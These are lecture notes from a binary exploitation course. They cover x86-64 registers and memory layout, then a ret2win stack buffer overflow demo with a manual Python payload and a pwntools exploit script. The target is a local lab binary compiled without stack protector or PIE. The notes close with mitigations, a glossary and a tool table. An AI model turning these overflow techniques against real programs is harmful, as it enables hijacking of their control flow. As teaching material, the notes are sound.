# Lecture 10 - Binary Exploitation

## Lecture notes

**Important concepts**

__RIP__ (Return Instruction pointer)
- Points to the next instructions the CPU will execute.

__RBP__ (Base Pointer)
- Marks the base of the current stack frame (used for accessing function variables)

__RSP__ (Stack Pointer)
- Points to the top of the stack (where the data is pushed/popped).

__please not that on linux stack grows down-wards__


**Different register categories**

__Special-purpose registers__
- RIP (Control flow), RSP (Stack management), RBP (stack frame reference).
__General-purpose registers__ 
- Used for arithmetic, data movement,...
__Calling conventions__
- Some registers are used for passing function arguments (RDI, RSI,...)

**OS and Architecture differences**
- Same architecture (for example x86_64) will use same registers regardless of OS.
- Different Operating Systems might follow different calling conventions.
- Linux/macOS uses RDI, RSI, RDX, RCX, R8, R9 for arguments.
- Windows uses RCX, RDX, R8, R9 for arguments.
- System call mechanisms might differ for example Linux uses specific registers while Windows has internal APIs.
most of the times the bugs that happen on x86_64 doesnt mean its the same on another operating system but it can happen(low chance).

**Memory layout**
Process memory, high to low addresses (Linux):
- __Stack__ - call frames, local variables, return addresses, saved registers. Grows down.
- __Heap__ - dynamic allocation (malloc/new). Grows up, freed manually.
- __BSS__ - uninitialized globals/statics, zeroed at runtime.
- __Data__ - initialized globals/statics, read/write.
- __Text__ - the code itself, usually read-only, lowest addresses.

**The stack frame**
- A function's frame holds: return address, saved RBP, local variables, saved registers.
- On return, the saved return address is popped into RIP and execution continues there.
- That saved return address is exactly what a buffer overflow overwrites.

**IMPORTANT**
- Instruction pointer (RIP/EIP) determines where program goes next.
- When writing function address, we change order of the
numbers and split them into parts with \x.
- Example: address 0x0000123456 becomes \x56\x34\x12\x00\x00

**Buffer overflow basics**
- As we saw in previous image we apply special compiler flags.
- Important take a way is that we did this to make this attack showcase possible without making it extremely complicated.
- Technique we are about to demonstrate is called ret2win (return to win) which is really common in CTFs

**Ret2Win**

- Ret2Win is one of the most well known and simple techniques.
- It overwrites the address that program is supposed to go to next and changes it to another function’s address.
- In CTFs and our example we will do it just to print the flag.
- In real-world attackers can combine this technique with ROP (Return-oriented programming) to gain code execution

**Finding the offset**
- Character 'A' = 0x41 in hex, easy to spot in a crashed address.
- Feed 31*A, crash, check if the faulting address ends in 41 -> one byte into RIP.
- Confirm with 32*A -> last four digits are 4141.
- Or calculate it from input size + alignment + architecture.

**Crafting the exploit (ret2win demo)**
Goal: call reachMe(), which is never called normally.
- reachMe address -> 0x401156
- Offset to reach RIP -> 40
- Payload = A * 40 + address of reachMe (written little-endian)
- Result: program prints "binExp - function reached!" = success.

Manual payload:
```python
reachMe = "\x56\x11\x40\x00\x00\x00\x00\x00"
offset = 40
print(chr(0x41) * offset + reachMe)
```

Note: the fixed address `\x56\x11\x40...` only works because the binary is compiled `-no-pie` (fixed load address). With PIE on, the address would change every run.

**Pwntools exploit**
Same exploit, cleaner:
```python
from pwn import *

elf = ELF("./program")
reachMe = elf.symbols["reachMe"]
print(f"ReachMe address = {hex(reachMe)}")

inputSize = 32
offset = inputSize + 8        # 32 buffer + 8 saved RBP = 40
payload = b"A" * offset
payload += p64(reachMe)       # handles little-endian for you

p = process("./program")
p.send(payload)
p.shutdown()
out = p.recvall(timeout=1)
print(out.decode(errors="ignore"))
```

**Mitigations - compilers & libc**
- Demo binary compiled with protections off on purpose: -fno-stack-protector -no-pie -g
- Modern compilers warn on unsafe reads (e.g. read into an undersized buffer triggers -Wstringop-overflow). Use -Wall / -Wextra for more.
- gets was removed from newer glibc (unsafe); fgets is the safe alternative.
- Many functions gained _s variants (e.g. strcpy_s) that do bounds checks automatically.

## Terminology glossary
[View in the central Terminology Glossary](https://github.com/dodokjo/CySec-KnowledgeBase4/wiki/Terminology-Glossary#lecture-10---binary-exploitation)

| Term | Definition | Context / Example | Related Concepts | Source |
| --- | --- | --- | --- | --- |
| Binary Exploitation | Exploiting vulnerabilities in compiled programs to cause unintended behaviour. | A memory safety vulnerability may allow a program's normal execution flow to be altered. | Buffer Overflow, Memory Corruption | Lecture 10 slides; Lab 10 |
| CPU Register | A small, fast storage location inside the CPU used to hold data, addresses or instructions-related information. | Registers hold temporary values during program execution. | CPU, RIP, RBP, RSP | Lecture 10 slides |
| RIP (Instruction Pointer) | An x86-64 register that identifies the address of the next instruction to execute. | RIP determines where program execution continues. | Control Flow, Return Address | Lecture 10 slides |
| RBP (Base Pointer) | A register commonly used as a reference point for the current stack frame. | A function can use RBP to access its local variables. | Stack Frame, RSP | Lecture 10 slides |
| RSP (Stack Pointer) | A register that points to the current top of the stack. | RSP changes when data is pushed onto or removed from the stack. | Stack, RBP | Lecture 10 slides |
| Calling Convention | A set of rules defining how functions receive arguments, return values and manage registers. | Linux and Windows use different calling conventions on x86-64. | CPU Registers, Function Calls | Lecture 10 slides |
| Stack | A memory region used to manage function calls, local variables and return addresses. | On x86-64 Linux, the stack grows towards lower memory addresses. | Stack Frame, RSP, Return Address | Lecture 10 slides |
| Heap | A memory region used for dynamic memory allocation during program execution. | A C program can allocate memory using `malloc()` and release it using `free()`. | Dynamic Memory, Memory Layout | Lecture 10 slides |
| Memory Layout | The organization of a process's virtual memory into different regions. | A typical process contains stack, heap, BSS, data and text regions. | Virtual Memory, Stack, Heap | Lecture 10 slides |
| Stack Frame | A section of the stack associated with a function call. | A stack frame may contain local variables, saved registers and a return address. | RBP, RSP, Function Calls | Lecture 10 slides |
| Return Address | A saved memory address indicating where execution should continue after a function returns. | After a function finishes, execution normally continues in the calling function. | RIP, Stack Frame, Control Flow | Lecture 10 slides; Lab 10 |
| Little-Endian | A byte ordering format in which the least significant byte is stored first. | x86-64 uses little-endian byte ordering for multi-byte values. | Memory Address, CPU Architecture | Lecture 10 slides |
| Buffer Overflow | A vulnerability that occurs when data is written beyond the allocated boundaries of a buffer. | An unchecked input operation may corrupt nearby memory. | Memory Corruption, Bounds Checking | Lecture 10 slides; Lab 10 |
| Offset | The distance in bytes between two locations in memory or a data structure. | A debugger can display the relative positions of variables in memory. | Memory Address, Stack Frame | Lecture 10 slides; Lab 10 |
| Ret2Win (Return to Win) | A control-flow hijacking technique commonly demonstrated in binary exploitation CTF challenges. | Lab 10 Part A demonstrates the security consequences of an unprotected return address. | Buffer Overflow, Return Address, Control Flow | Lecture 10 slides; Lab 10 |
| ROP (Return-Oriented Programming) | A code-reuse technique that uses existing machine instructions to produce unintended program behaviour. | ROP illustrates why preventing injected code execution alone is insufficient. | Code Reuse, Gadgets, Control Flow | Lecture 10 slides; Lab 10 |
| ROP Gadget | A short sequence of existing machine instructions commonly ending with a return instruction. | Existing executable code can contain instruction sequences relevant to code-reuse attacks. | ROP, Assembly, Machine Code | Lecture 10 slides; Lab 10 |
| Stack Canary | A security value used to detect certain forms of stack corruption before a function returns. | A program can terminate when its stack canary has been unexpectedly modified. | Buffer Overflow, Stack Protection | Lab 10 |
| PIE (Position-Independent Executable) | An executable designed to run at different memory addresses. | PIE allows the operating system to randomize the executable's base address when ASLR is enabled. | ASLR, Memory Address | Lecture 10 slides; Lab 10 |
| Debugging | The process of examining program execution to identify errors and understand behaviour. | GDB can help developers investigate crashes and inspect registers and memory. | GDB, Disassembly, Segmentation Fault | Lecture 10 slides; [GDB Introduction](https://beej.us/guide/bggdb/) |


## Tools & Commands

| Tool | Command | Purpose |
|---|---|---|
| Objdump | `objdump -d ./program` | Examine the assembly code of a given binary. |
| Objdump + grep | `objdump -d program \| grep ">:"` | List only function names and addresses (how we found `reachMe`). |
| ROPGadget | `ROPGadget --binary ./program` | Extract all `ret` gadgets from the program (useful for the lab). |
| Pwntools | `from pwn import *` | Python library for writing exploits; handles address conversion, sending payloads, reading output. |
| Checksec | `checksec --file=./program` | Check what protections the binary uses (NX, PIE, canary, RELRO). |
| GDB | `gdb ./program` | GNU Debugger — step through the program and inspect the stack/crashes. |

## Additional research

**1. Stack layout and offset calculation**

The offset depends on how the compiler organizes the stack frame, including local variables, saved registers, memory alignment and the CPU architecture.

The offset demonstrated in the lecture is specific to that compiled program. Knowing the buffer size alone is not always sufficient to determine the complete stack layout.

Understanding stack organization helps explain why buffer overflows can corrupt nearby memory and affect program execution.

**2. fflush() and the impact of \n**

The C standard library uses buffering to temporarily store output before displaying or transmitting it.

- `fflush(stdout)` forces buffered standard output to be written.
- `\n` represents a newline and normally triggers output when the stream is line-buffered.
- When output is redirected to a file or pipe, a newline may not immediately flush the buffer.

Understanding output buffering is important when debugging programs and communicating with interactive applications.

**3. Network communication using Pwntools**

Pwntools is a Python library that supports communication with local processes and remote network services.

Network communication involves sending and receiving bytes, handling timeouts and managing connections. Unlike local processes, remote services may introduce network delays and different buffering behaviour.

These concepts are useful when testing applications in authorized security environments.

### References

- Lecture 10 slides, especially slides 24, 29–31.
- [Pwntools documentation](https://docs.pwntools.com/en/stable/)
- [GDB Introduction](https://beej.us/guide/bggdb/)
- [Linux manual - fflush](https://man7.org/linux/man-pages/man3/fflush.3.html)
- [Linux manual - setbuf](https://man7.org/linux/man-pages/man3/setbuf.3.html)